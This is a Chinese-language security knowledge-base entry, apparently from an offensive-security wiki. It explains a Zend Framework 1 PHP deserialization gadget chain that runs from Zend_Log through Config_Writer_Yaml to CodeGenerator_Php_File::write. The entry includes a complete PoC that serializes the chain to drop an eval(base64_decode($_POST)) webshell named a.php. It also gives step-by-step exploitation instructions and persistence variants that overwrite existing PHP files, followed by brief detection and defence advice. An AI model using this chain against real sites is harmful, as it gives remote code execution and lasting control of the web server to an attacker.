---
id: web-php-deserialization-zf1-log-yaml-codegenerator-webshell-write
title: Zend Framework 1 反序列化 POP 链：Zend_Log __destruct 经 Mail 与 Config_Writer_Yaml 调用 CodeGenerator_Php_File::write 写 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: zf1-log-yaml-codegenerator-file-write-pop-chain
tags:
- php
- deserialization
- pop-chain
- zend-framework
- zf1
- file-write
- webshell
- call-user-func
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V955
  verified_at: '2026-11-18T05:41:21+08:00'
  notes: 已对照原文1.3.1与图05/06/07/08/09/10核对：PoC与原文代码逐行一致；Yaml::render的call_user_func(getYamlEncoder(),data)、File::write的file_put_contents(_filename,generate())、generate对_body的拼接均与图一致；调用栈与原文一致。未实际执行PoC。
url: /docs/web/php/deserialization/web-php-deserialization-zf1-log-yaml-codegenerator-webshell-write/
draft: false
kb_aliases:
- Zend Framework 1 写 shell 链
- Zend_Config_Writer_Yaml render
- Zend_CodeGenerator_Php_File write
- ZF1 file_put_contents 反序列化
- Zend_Log_Writer_Mail 写文件
---

## 一句话结论

Zend Framework 1 的 `Zend_Log::__destruct()` 遍历 `_writers` 调用 `shutdown()`，`Zend_Log_Writer_Mail::shutdown()` 对可控的 `_layout` 调用 `render()`；把 `_layout` 设为 `Zend_Config_Writer_Yaml`，其 `render()` 末尾 `call_user_func($this->getYamlEncoder(), $data)` 会以可控的 `_yamlEncoder` 作为 callable，设成 `[new Zend_CodeGenerator_Php_File(), 'write']` 即调用 `write()`，用 `file_put_contents($this->_filename, $this->generate())` 把可控 `_body` 写入可控文件名，形成任意 PHP 文件写/webshell。

## 原理

- **入口**：`Zend_Log::__destruct()` 中 `foreach ($this->_writers as $writer) { $writer->shutdown(); }`，`_writers` 由反序列化数据控制。
- **第一跳**：`Zend_Log_Writer_Mail::shutdown()` 在 `_eventsToMail` 非空、`_layout` 非空时执行 `$this->_mail->setBodyHtml($this->_layout->render())`。`_layout` 不校验类型，任何带 `render()` 的对象都可用；调用发生在 `setBodyHtml()` 实参求值阶段，因此 `_mail` 无需真实可用。
- **第二跳**：`Zend_Config_Writer_Yaml::render()` 读取 `$this->_config->toArray()/getSectionName()/getExtends()` 组织 `$data`，最后 `return call_user_func($this->getYamlEncoder(), $data);`，而 `getYamlEncoder()` 仅返回 `$this->_yamlEncoder` 属性，不校验是否为合法 YAML 编码器。
- **可变函数技巧**：把 `_yamlEncoder` 设为 PHP 数组 callable `[new Zend_CodeGenerator_Php_File(), 'write']`，`call_user_func` 就会调用该对象的 `write()` 方法——同一个 callable 数组机制也用于 Laminas 链中的 `call_user_func_array`。
- **sink**：`Zend_CodeGenerator_Php_File::write()`：
  ```php
  if ($this->_filename == '' || !is_writable(dirname($this->_filename))) {
      throw new Zend_CodeGenerator_Php_Exception('This code generator object is not writable.');
  }
  file_put_contents($this->_filename, $this->generate());
  ```
  `_filename` 与 `_body` 都可反序列化控制，只需目标目录对 PHP 进程可写。
- **内容生成**：`generate()` 在 `getBody()` 不以 `<?php` 开头时补上 `<?php` 头，然后把 `_body` 直接拼进输出。把 `_body` 设为 `@eval(base64_decode($_POST["Mrkaixin"]));`，最终落盘的 `a.php` 即为可执行的一句话 webshell。
- **前提绕过**：`render()` 前对 `_config` 的调用需要成立，用 `Zend_Config` 对象即可（`toArray()`、`getSectionName()`、`getExtends()` 均有实现）；`_extends` 为字符串时仅触发 foreach 告警，不影响后续执行。

## 触发条件

- 目标部署 Zend Framework 1，且存在可控的 `unserialize()` 入口。
- PHP 7.x 环境（该链在 ZF1/PHP 7 组合下验证；PHP 8 下部分隐式转换会报错，需按环境核对）。
- `_filename` 指向的目录对 Web 进程可写（如站点根目录、可访问的上传/缓存目录），且写入内容能在后续被访问或包含。

## 利用步骤

1. 确认 ZF1 与反序列化入口，确认可写目录路径。
2. 按 PoC 构造对象图：`Zend_Log._writers = [Zend_Log_Writer_Mail]`；Mail 的 `_eventsToMail` 非空、`_layout = Zend_Config_Writer_Yaml`；Writer 的 `_config = Zend_Config`、`_yamlEncoder = [Zend_CodeGenerator_Php_File, 'write']`；File 的 `_filename`/`_body` 为落盘路径与一句话。
3. `base64_encode(serialize(...))` 后提交，触发析构链。
4. 访问生成的 `a.php`，用 `Mrkaixin` 参数执行命令验证；测试后删除。

## PoC

```php
<?php
class Zend_Mail {}

class Zend_Log {
    protected $_writers;
    function __construct() { $this->_writers = [new Zend_Log_Writer_Mail()]; }
}

class Zend_Log_Writer_Mail {
    protected $_eventsToMail;
    protected $_mail;
    protected $_layoutEventsToMail;
    protected $_layout;
    function __construct() {
        $this->_mail = new Zend_Mail();
        $this->_eventsToMail = [1];
        $this->_layoutEventsToMail = "";
        $this->_layout = new Zend_Config_Writer_Yaml();
    }
}

class Zend_CodeGenerator_Php_File {
    protected $_filename;
    protected $_body;
    function __construct() {
        $this->_filename = "a.php";
        $this->_body = '@eval(base64_decode($_POST["Mrkaixin"]));';
    }
}

class Zend_Config {
    protected $_data;
    protected $_loadedSection;
    protected $_extends;
    function __construct() {
        $this->_loadedSection = "Mrkaixin";
        $this->_data = [];
        $this->_extends = "Mrkaixin";
    }
}

class Zend_Config_Writer_Yaml {
    protected $events;
    protected $_config;
    protected $_yamlEncoder;
    function __construct() {
        $this->events = "Mrkaixin";
        $this->_config = new Zend_Config();
        $this->_yamlEncoder = [new Zend_CodeGenerator_Php_File(), 'write'];
    }
}

echo base64_encode(serialize(new Zend_Log()));
```

## 变体与关联

- 同一入口的另一条链把 `_layout` 换成 `Zend_Layout`，经 Inflector/Callback 走到 `create_function` 代码执行，见 [[web-php-deserialization-zf1-loglayout-inflector-createfunction-rce]]。
- Laminas 链同样以 PHP 数组 callable 作为跳板（`call_user_func_array`），见 [[web-php-deserialization-laminas-log-phprenderer-call-helper-rce-webshell]]。
- 变体：`_filename` 不限于新文件，可覆盖已有 PHP 文件（配置、模板、入口文件）实现持久化；`_body` 以 `<?php` 开头时 `generate()` 不会重复加头，可写入完整脚本。
- 通用任意文件写中转 webshell 的思路可参考 [[web-php-deserialization-flysystem-adapter-cache-webshell]] 等文件写类 gadget。

## 检测与防御

- 防御：避免对不可信数据 `unserialize()`（JSON 或 `allowed_classes` 白名单）；Web 目录与配置目录禁止 PHP 进程写入；生产环境部署只读文件系统与 WAF 侧序列化数据检测。
- 检测：请求中出现 base64 编码的 PHP 序列化串；Web 目录新增/被修改的 PHP 文件（尤其含 `eval`/`base64_decode` 的一句话）；文件完整性监控告警。
- 加固：ZF1 已停止维护，应迁移到受支持的框架版本；应用与 Web 服务分权运行，限制写入路径。
